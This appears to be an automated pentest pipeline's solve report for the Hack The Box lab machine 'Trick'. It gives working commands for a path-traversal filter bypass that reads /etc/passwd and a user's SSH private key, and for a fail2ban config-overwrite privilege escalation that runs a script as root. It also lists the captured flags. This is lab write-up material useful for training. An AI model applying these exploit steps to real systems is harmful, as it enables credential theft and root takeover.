# Trick (HTB machine 477)

- **Difficulty** 44 (Easy), Linux
- **Started** 2026-11-27T12:15:51Z, IP `10.129.138.109`
- **ArTeX task** 131
- **User flag** `2e5a0c5a33133799232abf28127a5253` — accepted
- **Root flag** `5104a574af75249f64482fa9d2bb285b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 80 blobs referencing `10.129.138.109`.
- ArTeX task `131`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — preprod-marketing.trick.htb index.php 'page' parameter is directory-traversal injectable, allowing arbitrary file read including /etc/passwd and michael's SSH … (finding #262, `Path traversal / Local File Inclusion`)
  - **high** — User michael (group 'security') can replace /etc/fail2ban/action.d/iptables-multiport.conf and restart fail2ban via NOPASSWD sudo; a custom actionstart command … (finding #263, `Privilege escalation via writable fail2ban action config`)

## Evidence-backed expansion

### Enumeration

- Asset: preprod-marketing.trick.htb → 10.129.138.109:80 (nginx/1.14.2, PHP). The vhost was discovered from the public AXFR of trick.htb, which returned preprod-payroll.trick.htb 604800 IN CNAME trick.htb.; the marketing site was found by Host/vhost enumeration. (finding #262)
- Interface: GET /index.php, parameter page (any value that ends in a traversed path). (finding #262)
- Exposure: every file readable by the PHP/webserver account, including /etc/passwd and /home/michael/.ssh/id_rsa. No application version banner was observable (only the nginx string). (finding #262)
- Related, not merged: finding 263 (node 1680) is the separate fail2ban privilege escalation reached with the michael account obtained here. No other LFI/path-traversal finding exists for this task. (finding #262)
- Asset: 10.129.138.109 (trick.htb), user michael (uid in group security, gid 1002). (finding #263)
- Package: fail2ban 0.10.2-2.1 (<password omitted> v0.10.2), Debian/Ubuntu init script /etc/init.d/fail2ban → systemd unit /lib/systemd/system/fail2ban.service (ExecStart=/usr/bin/fail2ban-server -xf start, no User=, comments confirm "If not set, fail2ban will run as … (finding #263)
- Interface/parameter: /etc/fail2ban/action.d/iptables-multiport.conf (actionstart, actionban shell commands), used by the [sshd] jail via banaction = iptables-multiport (/etc/fail2ban/jail.conf:167) and enabled by /etc/fail2ban/jail.d/defaults-debian.conf ([sshd] … (finding #263)
- Sudo rule: (root) NOPASSWD: <redacted> restart. (finding #263)
- Same defect applies to every file in /etc/fail2ban/action.d/ (all writable by group security), not just the one file used here. (finding #263)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #262 (high, `Path traversal / Local File Inclusion`) — preprod-marketing.trick.htb index.php 'page' parameter is directory-traversal injectable, allowing arbitrary file read including /etc/passwd and michael's SSH private key id_rsa …**
- **Attack path:** The marketing site at http://preprod-marketing.trick.htb (10.129.138.109, nginx/1.14.2 + PHP) exposes an unauthenticated Local File Inclusion (path traversal) in the page parameter of index.php. A single-pass ../ blacklist is bypassed with the ....// sequence, allowing arbitrary reads as the web account. Two reads were sufficient to take over the host's user account: /etc/passwd (to identify michael) and /home/michael/.ssh/id_rsa (a 1823-byte OpenSSH private key), which was then used to log in over SSH as michael and read /home/michael/user.txt.
- **Reproduction / commands:** (1) Point the vhost at the target (either append 10.129.138.109 preprod-marketing.trick.htb to /etc/hosts, or use curl --resolve): curl -s --noproxy '*' --resolve preprod-marketing.trick.htb:80:10.129.138.109 http://preprod-marketing.trick.htb/ → HTTP/1.1 200 OK, Server … (2) Confirm the baseline index.php renders (200) and that the page parameter selects content. (3) Send the traversal payload (....// repeated four times, which survives a one-pass ../ strip and collapses to ../../../../): curl -s --noproxy '*' --resolve preprod-marketing.trick.htb:80:10.129.138.109 … (4) Compare with the naive payload page=../../../../etc/passwd (empty response) to show the filter exists but is bypassable.

**Finding #263 (high, `Privilege escalation via writable fail2ban action config`) — User michael (group 'security') can replace /etc/fail2ban/action.d/iptables-multiport.conf and restart fail2ban via NOPASSWD sudo; a custom actionstart command is executed as root …**
- **Attack path:** On HTB "Trick" (10.129.138.109), the low-privileged user michael belongs to the security group, which has write access to /etc/fail2ban/action.d/ (mode drwxrwx--- root:<redacted>), and michael is granted (root) NOPASSWD: <redacted> restart. Because fail2ban-server runs as root and executes the actionstart/actionban commands read from those config files through a shell, replacing iptables-multiport.conf with an arbitrary command and restarting the service executes that command as root — here, copying /root/root.txt into michael's home and reading the root flag.
- **Reproduction / commands:** (1) Confirm the permissions and the sudo rule: (2) Back up the shipped action file and install a minimal replacement whose actionstart runs an attacker script (removing the [INCLUDES] section is what makes actionstart run at jail start instead of being deferred): cat > /home/michael/mpnew <<"EOF" [Definition] … (3) Install the payload script: printf '#!/bin/sh\ncp /root/root.txt /tmp/rootcopy.txt\nchmod 644 /tmp/rootcopy.txt\ncp /root/root.txt /home/michael/root.txt\nchmod 644 /home/michael/root.txt\necho ran > /tmp/pwned_marker\n' > /home/michael/pwn.sh chmod +x … (4) Validate and restart the root service through the NOPASSWD sudo entry: fail2ban-client -t # OK: configuration test is successful

### Privilege escalation

- **Finding #262 (high) — preprod-marketing.trick.htb index.php 'page' parameter is directory-traversal injectable, allowing arbitrary file read including /etc/passwd and …:** The marketing site at http://preprod-marketing.trick.htb (10.129.138.109, nginx/1.14.2 + PHP) exposes an unauthenticated Local File Inclusion (path traversal) in the page parameter of index.php. A single-pass ../ blacklist is bypassed with the ....// sequence, allowing arbitrary reads as the web account. Two reads were sufficient to take over the host's user account: /etc/passwd (to identify michael) and /home/michael/.ssh/id_rsa (a 1823-byte OpenSSH private key), which was …
- **Finding #263 (high) — User michael (group 'security') can replace /etc/fail2ban/action.d/iptables-multiport.conf and restart fail2ban via NOPASSWD sudo; a custom …:** On HTB "Trick" (10.129.138.109), the low-privileged user michael belongs to the security group, which has write access to /etc/fail2ban/action.d/ (mode drwxrwx--- root:<redacted>), and michael is granted (root) NOPASSWD: <redacted> restart. Because fail2ban-server runs as root and executes the actionstart/actionban commands read from those config files through a shell, replacing iptables-multiport.conf with an arbitrary command and restarting the service executes that …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 477).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=131` has status `done`, completed `2026-11-27T12:27:26.708951+00:00`.
- Findings recorded for this task: 2 (finding IDs #262, #263).
- Measured impact recorded in finding reports: #262: Traversal bypass rate: 1 of 3 payload variants. page=....//....//....//....//etc/passwd returned the passwd file; plain page=../../../../etc/passwd returned an empty body and page=php://filter/convert.base64-encode/resource=index also returned an empty body (the filter strips … | #263: Executed live on the target (SSH session as michael). After one sudo /etc/init.d/fail2ban restart with the modified action file, 3 of 3 expected root-owned artefacts appeared (/home/michael/root.txt, /tmp/rootcopy.txt, /tmp/pwned_marker), all owned by root:root; the two copies …

### Source references

- Queue entry: `notes/queue.json` (id 477, slug `trick-477`, state `solved`, retired `true`).
- Task record: `data/tasks/131/` (7 files; task name `HTB Trick (10.129.138.109)`).
- Local ARTEX task DB findings: #262, #263.
- Captured transcripts: `data/transcripts/conv-263.jsonl`, `data/transcripts/conv-264.jsonl`, `data/transcripts/exp131-planner.jsonl`, `data/transcripts/exp131-worker-i1675.jsonl`, `data/transcripts/exp131-worker-i1681.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 80 blobs referencing `10.129.138.109`.
- Historical ARTEX run log: `.work/logs/box-477.log` (main checkout).
